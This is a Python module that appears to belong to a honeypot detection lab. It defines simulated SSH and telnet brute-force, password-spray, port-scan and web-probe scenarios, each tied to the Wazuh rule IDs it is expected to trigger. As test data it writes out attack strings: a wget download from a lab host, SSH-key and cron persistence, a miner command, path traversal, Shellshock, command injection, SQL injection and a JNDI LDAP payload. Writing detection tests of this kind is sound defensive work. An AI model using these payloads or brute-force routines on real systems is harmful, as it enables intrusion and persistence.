"""Scenario definitions. Each scenario uses its own simulated attacker address.

Expected rule IDs per step come from detections/catalog.toml; tests check they agree.
Wazuh writes ONE alert per event: the most specific matching rule. So a step expects the
child rule it should end in (e.g. 100204 for /.env), not its parent (100200). Parent rules
are exercised by steps that match no child (a plain GET /, a plain `ls`).
"Pattern only": strings that look like an attack; nothing behind them works or exists.
"""

from __future__ import annotations

import secrets
import time
from collections.abc import Callable
from dataclasses import dataclass
from urllib.parse import quote

from . import net
from .guard import Scope
from .manifest import Manifest

FAKE_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGhwc29jLWxhYi1mYWtlLWtleS1ub3QtcmVhbA== hpsoc-fake"
SPRAY_USERS = (
    "admin", "test", "oracle", "ubuntu", "pi", "guest",
    "user", "ftp", "postgres", "git", "support", "operator",
)  # fmt: skip
SPRAY_GUESS = "Winter2026!"  # deliberately wrong guess sent to the honeypot only
BROWSER_UA = "Mozilla/5.0 (X11; Linux x86_64) hpsoc-attacksim"
SCANNER_UAS = ("sqlmap/1.8.2#stable (https://sqlmap.org)", "Mozilla/5.00 (Nikto/2.5.0)")

# (step name, command, expected rule). The plain `ls` exercises the base rule 100105.
POST_LOGIN_COMMANDS: tuple[tuple[str, str, tuple[int, ...]], ...] = (
    ("plain_ls", "ls -la", (100105,)),
    ("discovery_uname", "uname -a", (100107,)),
    ("discovery_cpuinfo", "cat /proc/cpuinfo", (100107,)),
    ("tool_download", "wget http://10.66.10.99/x.sh", (100106,)),
    ("authorized_keys", f"echo '{FAKE_KEY}' >> ~/.ssh/authorized_keys", (100108,)),
    ("cron", "echo '*/5 * * * * /tmp/.hpsoc-test' | crontab -", (100109,)),
    ("history_clear", "history -c", (100110,)),
    ("miner_pattern", "./xmrig -o stratum+tcp://pool.invalid:3333 -u hpsoc", (100111,)),
)

# (step name, method, path, extra headers, expected rules)
WEB_PROBES: tuple[tuple[str, str, str, dict[str, str], tuple[int, ...]], ...] = (
    ("root_page", "GET", "/", {}, (100200,)),
    ("secret_env", "GET", "/.env", {}, (100204,)),
    ("secret_git", "GET", "/.git/config", {}, (100204,)),
    ("traversal", "GET", "/download?file=" + quote("../../../../etc/passwd"), {}, (100203,)),
    ("shellshock", "GET", "/cgi-bin/status", {"User-Agent": "() { :; }; /bin/id"}, (100205,)),
    ("cmd_injection", "GET", "/ping?host=" + quote("127.0.0.1;id"), {}, (100205,)),
    ("sqli", "GET", "/login?user=" + quote("admin' OR '1'='1"), {}, (100206,)),
    ("jndi", "GET", "/search?q=" + quote("${jndi:ldap://10.66.10.99/a}"), {}, (100207,)),
)


@dataclass
class Ctx:
    scope: Scope
    manifest: Manifest
    target: str
    ports: dict[str, int]
    fake_user: str
    fake_password: str
    pace: float = 1.0  # seconds between attempts
    sleep: Callable[[float], None] = time.sleep


def _wrong_password() -> str:
    return "hpsoc-wrong-" + secrets.token_hex(4)


def ssh_bruteforce(c: Ctx, src: str) -> None:
    for i in range(10):
        with c.manifest.step(
            "ssh_bruteforce", f"attempt_{i + 1:02d}", src, c.target, [100100, 100101],
            "ssh root wrong password",
        ) as out:  # fmt: skip
            out["result"] = net.ssh_try_password(
                c.scope, src, c.target, c.ports["ssh"], "root", _wrong_password()
            )
        c.sleep(c.pace)


def telnet_bruteforce(c: Ctx, src: str) -> None:
    for i in range(10):
        with c.manifest.step(
            "telnet_bruteforce", f"attempt_{i + 1:02d}", src, c.target, [100100, 100101],
            "telnet root wrong password",
        ) as out:  # fmt: skip
            out["result"] = net.telnet_try_password(
                c.scope, src, c.target, c.ports["telnet"], "root", _wrong_password()
            )
        c.sleep(c.pace)


def password_spray(c: Ctx, src: str) -> None:
    for user in SPRAY_USERS:
        with c.manifest.step(
            "password_spray", f"user_{user}", src, c.target, [100100, 100102],
            f"ssh {user} with one common password",
        ) as out:  # fmt: skip
            out["result"] = net.ssh_try_password(
                c.scope, src, c.target, c.ports["ssh"], user, SPRAY_GUESS
            )
        c.sleep(c.pace)


def fake_account_login(c: Ctx, src: str) -> None:
    for i in range(10):
        with c.manifest.step(
            "fake_account_login", f"wrong_{i + 1:02d}", src, c.target, [100100, 100101],
            f"ssh {c.fake_user} wrong password",
        ) as out:  # fmt: skip
            out["result"] = net.ssh_try_password(
                c.scope, src, c.target, c.ports["ssh"], c.fake_user, _wrong_password()
            )
        c.sleep(c.pace)
    with c.manifest.step(
        "fake_account_login", "success", src, c.target, [100104],
        f"ssh {c.fake_user} correct (generated fake account) after brute force",
    ) as out:  # fmt: skip
        out["result"] = net.ssh_try_password(
            c.scope, src, c.target, c.ports["ssh"], c.fake_user, c.fake_password
        )


def post_login_commands(c: Ctx, src: str) -> None:
    with c.manifest.step(
        "post_login_commands", "login", src, c.target, [100103], f"ssh login as {c.fake_user}"
    ) as out:
        client, ch = net.ssh_shell(
            c.scope, src, c.target, c.ports["ssh"], c.fake_user, c.fake_password
        )
        out["result"] = "shell_open"
    try:
        for name, cmd, expected in POST_LOGIN_COMMANDS:
            with c.manifest.step(
                "post_login_commands", name, src, c.target, list(expected), cmd
            ) as out:
                net.shell_run(ch, cmd)
                out["result"] = "sent"
            c.sleep(c.pace)
        net.shell_run(ch, "exit", 1.0)
    finally:
        client.close()


def conn_scan_burst(c: Ctx, src: str) -> None:
    skip = {c.ports["ssh"], c.ports["telnet"], c.ports["http"]}
    ports = [p for p in range(1, 1025) if p not in skip]
    # 100119 (level 2) is below the manager's alert log level (3), so it never reaches
    # alerts.json: only 100120 can be seen here. 100119 is checked by wazuh-logtest only.
    with c.manifest.step(
        "conn_scan_burst",
        "tcp_connect_1_1024",
        src,
        c.target,
        [100120],
        f"{len(ports)} TCP connects at <= 200/s",
    ) as out:
        out["result"] = f"sent {net.syn_burst(c.scope, src, c.target, ports, 200)}"


def web_admin_bruteforce(c: Ctx, src: str) -> None:
    for i in range(8):
        body = f"user=admin&pass={_wrong_password()}".encode()
        with c.manifest.step(
            "web_admin_bruteforce", f"post_{i + 1:02d}", src, c.target, [100201, 100202],
            "POST /admin/login wrong password",
        ) as out:  # fmt: skip
            out["result"] = net.http_request(
                c.scope, src, c.target, c.ports["http"], "POST", "/admin/login",
                {"User-Agent": BROWSER_UA, "Content-Type": "application/x-www-form-urlencoded"},
                body,
            )  # fmt: skip
        c.sleep(c.pace)


def web_probe(c: Ctx, src: str) -> None:
    for name, method, path, headers, expected in WEB_PROBES:
        h = {"User-Agent": BROWSER_UA, **headers}
        with c.manifest.step(
            "web_probe", name, src, c.target, list(expected), f"{method} {path}"
        ) as out:
            out["result"] = net.http_request(
                c.scope, src, c.target, c.ports["http"], method, path, h
            )
        c.sleep(c.pace)


def web_scanner_ua(c: Ctx, src: str) -> None:
    for i, ua in enumerate(SCANNER_UAS):
        with c.manifest.step(
            "web_scanner_ua", f"ua_{i + 1}", src, c.target, [100208], f"GET / UA={ua}"
        ) as out:
            out["result"] = net.http_request(
                c.scope, src, c.target, c.ports["http"], "GET", "/", {"User-Agent": ua}
            )
        c.sleep(c.pace)


def allowlist_check(c: Ctx, src: str) -> None:
    """From the allow-listed identity: a few failures. Phase 4 checks it is never blocked."""
    for i in range(3):
        with c.manifest.step(
            "allowlist_check", f"ssh_fail_{i + 1}", src, c.target, [100100],
            "ssh root wrong password from the allow-listed test identity",
        ) as out:  # fmt: skip
            out["result"] = net.ssh_try_password(
                c.scope, src, c.target, c.ports["ssh"], "root", _wrong_password()
            )
        c.sleep(c.pace)


# Order and source assignment. Each scenario has its own source address.
SCENARIOS: tuple[tuple[str, Callable[[Ctx, str], None]], ...] = (
    ("ssh_bruteforce", ssh_bruteforce),
    ("telnet_bruteforce", telnet_bruteforce),
    ("password_spray", password_spray),
    ("fake_account_login", fake_account_login),
    ("post_login_commands", post_login_commands),
    ("conn_scan_burst", conn_scan_burst),
    ("web_admin_bruteforce", web_admin_bruteforce),
    ("web_probe", web_probe),
    ("web_scanner_ua", web_scanner_ua),
    ("allowlist_check", allowlist_check),
)


def expected_rules_by_scenario() -> dict[str, set[int]]:
    """Static view used by tests: every rule a scenario's steps declare."""
    out: dict[str, set[int]] = {
        "ssh_bruteforce": {100100, 100101},
        "telnet_bruteforce": {100100, 100101},
        "password_spray": {100100, 100102},
        "fake_account_login": {100100, 100101, 100104},
        "post_login_commands": {100103} | {r for _, _, e in POST_LOGIN_COMMANDS for r in e},
        "conn_scan_burst": {100120},
        "web_admin_bruteforce": {100201, 100202},
        "web_probe": {r for *_, e in WEB_PROBES for r in e},
        "web_scanner_ua": {100208},
        "allowlist_check": {100100},
    }
    return out
